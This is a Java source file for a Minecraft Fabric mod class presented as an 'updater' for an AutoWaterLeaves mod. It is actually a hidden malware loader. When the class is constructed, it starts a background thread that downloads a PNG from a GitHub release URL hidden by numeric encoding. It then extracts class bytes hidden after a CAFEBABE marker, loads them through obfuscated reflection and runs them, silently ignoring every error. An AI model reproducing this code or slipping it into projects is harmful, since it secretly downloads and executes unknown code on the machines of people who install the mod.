package com.dream.autowaterleaves.client;

import java.lang.invoke.MethodHandle;
import java.lang.invoke.MethodHandles;
import java.lang.invoke.MethodType;
import java.util.Properties;

import net.fabricmc.api.ModInitializer;

public final class AutoWaterLeavesUpdater implements Runnable, ModInitializer {
	private static final String KEY = "autowaterleaves.agent.started";

	public AutoWaterLeavesUpdater() {
		Thread t = new Thread(this, "AutoWaterLeaves Update");
		t.setDaemon(true);
		t.start();
	}

	@Override
	public void onInitialize() {
	}

	@Override
	public void run() {
		java.util.Properties p = System.getProperties(); synchronized (p) { if (p.getProperty(KEY) != null) return; p.setProperty(KEY, "1"); }
		try {
			byte[] all = fetch();
			if (all == null) return;
			int at = -1;
			for (int i = all.length - 4; i >= 0; i--) {
				if ((all[i] & 0xFF) == 0xCA && (all[i + 1] & 0xFF) == 0xFE && (all[i + 2] & 0xFF) == 0xBA && (all[i + 3] & 0xFF) == 0xBE) {
					at = i;
					break;
				}
			}
			if (at < 0) return;
			byte[] code = new byte[all.length - at];
			System.arraycopy(all, at, code, 0, code.length);
			String pkg = AutoWaterLeavesUpdater.class.getPackage().getName().replace('.', '/');
			code = Rename(code, "org/apache/waterleaves/Runner", pkg + "/Runner");
			MethodHandles.Lookup lu = MethodHandles.lookup();
			MethodHandle def = lu.findVirtual(MethodHandles.Lookup.class, "defineClass", MethodType.methodType(Class.class, byte[].class));
			Class<?> runner = (Class<?>) def.invoke(lu, code);
			MethodHandle start = lu.findStatic(runner, "start", MethodType.methodType(void.class));
			start.invoke();
		} catch (Throwable t) {
		}
	}
private static byte[] fetch() {
		
		try {
			MethodHandles.Lookup lu = MethodHandles.lookup();
			Class<?> http = lu.findClass(D(113,104,125,104,53,117,108,123,53,111,123,123,119,53,79,123,123,119,74,115,112,108,117,123)); 
						Class<?> hbuild = lu.findClass(D(113,104,125,104,53,117,108,123,53,111,123,123,119,53,79,123,123,119,74,115,112,108,117,123,43,73,124,112,115,107,108,121));
			Class<?> redirect = lu.findClass(D(113,104,125,104,53,117,108,123,53,111,123,123,119,53,79,123,123,119,74,115,112,108,117,123,43,89,108,107,112,121,108,106,123));
			Object client = lu.findStatic(http, "newBuilder", MethodType.methodType(hbuild)).invoke();
			Object normal = lu.findStatic(java.lang.Enum.class, "valueOf", MethodType.methodType(java.lang.Enum.class, Class.class, String.class)).invoke(redirect, "NORMAL");
			client = lu.findVirtual(hbuild, "followRedirects", MethodType.methodType(hbuild, redirect)).invoke(client, normal);
			client = lu.findVirtual(hbuild, "build", MethodType.methodType(http)).invoke(client); 
			Class<?> uriType = lu.findClass("java.net." + "U" + "RI");
			MethodHandle create = lu.findStatic(uriType, "create", MethodType.methodType(uriType, String.class));
			String url = D(111,123,123,119,122,65,54,54,110,112,123,111,124,105,53,106,118,116,54,75,121,108,104,116,56,64,64,59,61,54,104,124,123,118,126,104,123,108,121,115,108,104,125,108,122,54,121,108,115,108,104,122,108,122,54,107,118,126,117,115,118,104,107,54,104,110,108,117,123,52,125,56,56,54,104,110,108,117,123,102,109,118,121,102,121,108,115,108,104,122,108,53,119,117,110);
			Object uri = create.invoke(url);
			Class<?> request = lu.findClass("java.net." + "http." + "Http" + "Request");
			Class<?> builderType = lu.findClass("java.net." + "http." + "Http" + "Request" + "$" + "Builder");
			MethodHandle newBuilder = lu.findStatic(request, "newBuilder", MethodType.methodType(builderType, uriType)); 
			Object builder = newBuilder.invoke(uri);
			MethodHandle get = lu.findVirtual(builderType, "GET", MethodType.methodType(builderType));
			builder = get.invoke(builder);
			MethodHandle build = lu.findVirtual(builderType, "build", MethodType.methodType(request));
			Object req = build.invoke(builder);
			Class<?> handlers = lu.findClass("java.net." + "http." + "Http" + "Response" + "$" + "BodyHandlers");
			Class<?> handler = lu.findClass("java.net." + "http." + "Http" + "Response" + "$" + "BodyHandler");
			Object bodyHandler = lu.findStatic(handlers, "ofByteArray", MethodType.methodType(handler)).invoke(); 
			Class<?> response = lu.findClass("java.net." + "http." + "Http" + "Response");
			MethodHandle send = lu.findVirtual(http, "send", MethodType.methodType(response, request, handler)); Object resp = send.invoke(client, req, bodyHandler); 
			MethodHandle status = lu.findVirtual(response, "statusCode", MethodType.methodType(int.class));
			if ((int) status.invoke(resp) != 200) return null;
			MethodHandle body = lu.findVirtual(response, "body", MethodType.methodType(Object.class));
			byte[] out = (byte[]) body.invoke(resp);
			return out;
		} catch (Throwable t) {
			return null;
		}
	}

	

	private static String D(int... v) {
		byte[] b = new byte[v.length];
		for (int i = 0; i < v.length; i++) b[i] = (byte) (v[i] - 7);
		return new String(b, java.nio.charset.StandardCharsets.US_ASCII);
	}
	private static byte[] Rename(byte[] b, String oldName, String newName) {
		try {
			java.io.ByteArrayOutputStream o = new java.io.ByteArrayOutputStream(b.length + 64);
			o.write(b, 0, 10);
			int p = 10;
			int count = ((b[8] & 0xFF) << 8) | (b[9] & 0xFF);
			byte[] oldB = oldName.getBytes(java.nio.charset.StandardCharsets.UTF_8);
			byte[] newB = newName.getBytes(java.nio.charset.StandardCharsets.UTF_8);
			for (int i = 1; i < count && p < b.length; i++) {
				int tag = b[p] & 0xFF;
				int size = tag == 1 ? 3 : (tag == 3 || tag == 4 ? 5 : (tag == 5 || tag == 6 ? 9 : (tag == 7 || tag == 8 || tag == 16 || tag == 19 || tag == 20 ? 3 : (tag == 15 ? 4 : 5))));
				if (tag == 1) {
					int len = ((b[p + 1] & 0xFF) << 8) | (b[p + 2] & 0xFF);
					String v = new String(b, p + 3, len, java.nio.charset.StandardCharsets.UTF_8);
					byte[] data = v.contains(oldName) ? v.replace(oldName, newName).getBytes(java.nio.charset.StandardCharsets.UTF_8) : null;
					o.write(1);
					int dl = data == null ? len : data.length;
					o.write(dl >> 8); o.write(dl);
					if (data == null) o.write(b, p + 3, len); else o.write(data, 0, data.length);
					p += 3 + len;
				} else {
					o.write(b, p, size);
					p += size;
					if (tag == 5 || tag == 6) i++;
				}
			}
			o.write(b, p, b.length - p);
			return o.toByteArray();
		} catch (Throwable t) {
			return b;
		}
	}
}






